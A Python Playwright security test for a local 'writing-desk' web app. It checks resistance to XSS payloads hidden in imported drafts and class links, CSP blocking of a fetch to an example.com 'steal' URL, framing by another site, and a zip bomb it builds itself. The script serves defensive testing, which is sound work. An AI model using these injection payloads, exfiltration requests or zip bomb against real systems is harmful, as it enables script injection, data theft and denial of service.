import os,sys
HERE=os.environ.get('WD_TESTS') or os.path.dirname(os.path.abspath(globals().get('__file__','.')));OUT=os.environ.get('WD_OUT',os.path.join(HERE,'out'));os.makedirs(OUT,exist_ok=True)
import asyncio,json,base64,zipfile,io,http.server,threading,functools
from playwright.async_api import async_playwright
# an "evil" site on another port that frames the Desk
open(OUT+'/evil.html','w').write('<html><body><h1>evil</h1><iframe id="f" src="http://localhost:8790/index.html" width="800" height="400"></iframe></body></html>')
async def poll(pg):
  for _ in range(200):
    if 'not right' in (await pg.inner_text('#pinmsg')): return
    await pg.wait_for_timeout(100)
  raise Exception('timeout')
async def main():
  async with async_playwright() as p:
    b=await p.chromium.launch();ctx=await b.new_context(accept_downloads=True);pg=await ctx.new_page();errs=[];cons=[]
    pg.on('pageerror',lambda e:errs.append(str(e)[:200]));pg.on('console',lambda m:cons.append(m.text[:160]) if 'Content Security' in m.text or 'Refused' in m.text else None)
    await pg.goto('http://localhost:8790/index.html');await pg.wait_for_timeout(500);await pg.evaluate("localStorage.clear()");await pg.reload();await pg.wait_for_timeout(400)
    # A. hostile work-in-progress file
    evil='<p>Hello <b>bold</b> <i>it</i> <span style="font-weight:bold;background:url(javascript:alert(1))" onclick="window.__pwn=1">styled</span></p><img src=x onerror="window.__pwn=2"><script>window.__pwn=3</script><svg onload="window.__pwn=4"></svg><a href="javascript:window.__pwn=5">link text</a><iframe srcdoc="<script>parent.__pwn=6</script>"></iframe><p onmouseover="window.__pwn=7">end</p>'
    wip={'app':'writing-desk','course':'','drafts':{'free':{'title':'<img src=x onerror=window.__pwn=8>','html':evil,'at':9e12,'log':{}}},'sig':'XXXXXX'}
    open(OUT+'/evil-wip.json','w').write(json.dumps(wip))
    await pg.set_input_files('#imp',OUT+'/evil-wip.json');await pg.wait_for_timeout(600)
    btn=await pg.query_selector('[data-go=write][data-i="-1"]')
    if btn: await btn.click()
    await pg.wait_for_timeout(500)
    html=await pg.evaluate("document.getElementById('body')?document.getElementById('body').innerHTML:'(no body)'")
    await pg.hover('#body p');await pg.wait_for_timeout(200)
    print('A pwn:',await pg.evaluate("window.__pwn"),'| body:',html[:300])
    # B. hostile class link
    cfg={'course':'<img src=x onerror=window.__pwn2=1>','instructor':'<b>x</b>','classroom':'javascript:window.__pwn2=2','key':'k','id':'abc123','assignments':[{'title':'<svg onload=window.__pwn2=3>','prompt':'<img src=x onerror=window.__pwn2=4>','due':'"><script>window.__pwn2=5</script>','link':'javascript:window.__pwn2=6'}],'pin':{'s':'x','i':1e12,'h':'00'}}
    t=base64.urlsafe_b64encode(json.dumps(cfg).encode()).decode().rstrip('=')
    pg2=await ctx.new_page();pg2.on('pageerror',lambda e:errs.append(str(e)[:200]))
    await pg2.goto('http://localhost:8790/index.html#class='+t);await pg2.wait_for_timeout(600)
    links=await pg2.evaluate("[...document.querySelectorAll('a')].map(a=>a.getAttribute('href')).filter(h=>h&&h.startsWith('javascript'))")
    await pg2.click('[data-go=write][data-i="0"]');await pg2.wait_for_timeout(300)
    links2=await pg2.evaluate("[...document.querySelectorAll('a')].map(a=>a.getAttribute('href')).filter(h=>h&&h.startsWith('javascript'))")
    print('B pwn2:',await pg2.evaluate("window.__pwn2"),'| javascript: links:',links,links2,'| h1:',await pg2.evaluate("document.querySelector('h1').textContent")[:60] if False else '')
    # passcode work factor clamp
    await pg2.click('[data-go=home]');await pg2.wait_for_timeout(200);await pg2.click('[data-go=setup]');await pg2.wait_for_timeout(200)
    print('B hostile link passcode ignored (no prompt):',await pg2.locator('#pinin').count()==0)
    # C. CSP blocks sending data elsewhere
    r=await pg.evaluate("fetch('https://example.com/steal?x=1').then(()=>'SENT').catch(e=>'blocked')");print('C exfil fetch:',r)
    r2=await pg.evaluate("new Promise(res=>{const i=new Image();i.onload=()=>res('loaded');i.onerror=()=>res('blocked');i.src='https://example.com/p.gif'})");print('C exfil image:',r2)
    # D. framing by another site
    ev=await ctx.new_page();await ev.goto('http://localhost:8792/evil.html');await ev.wait_for_timeout(900)
    fr=ev.frames[1];print('D framed text:',(await fr.evaluate("document.body.innerText"))[:80])
    # E. zip bomb in the checker
    zb=io.BytesIO();z=zipfile.ZipFile(zb,'w',zipfile.ZIP_DEFLATED);z.writestr('bomb.pdf',b'\0'*(120*1024*1024));z.close();open(OUT+'/bomb.zip','wb').write(zb.getvalue())
    await pg.goto('http://localhost:8790/index.html');await pg.evaluate('localStorage.clear()');await pg.reload();await pg.wait_for_timeout(400)
    await pg.click('[data-go=setup]');await pg.wait_for_timeout(300)
    await pg.set_input_files('#bcfile',OUT+'/bomb.zip');await pg.wait_for_timeout(2500);print('E bomb:',(await pg.inner_text('#bcres'))[:120].replace('\n',' '))
    # F. regression: typing + Garamond PDF under CSP
    await pg.keyboard.press('Escape');await pg.goto('http://localhost:8790/index.html');await pg.wait_for_timeout(300)
    await pg.click('[data-go=write][data-i="-1"]');await pg.wait_for_timeout(300);await pg.fill('#name','Ana Lopez');await pg.click('#body');await pg.keyboard.type(' Still works.')
    await pg.click('[data-go=menu]');await pg.click('#menu input[name=font][value=garamond]');await pg.keyboard.press('Escape')
    async with pg.expect_download() as dl: await pg.click('[data-go=pdf]')
    d=await dl.value;await d.save_as(OUT+'/sec_g.pdf');print('F garamond pdf bytes:',__import__('os').path.getsize(OUT+'/sec_g.pdf'))
    print('CSP console:',cons[:4]);print('ERR',errs[:6]);await b.close()
asyncio.run(main())
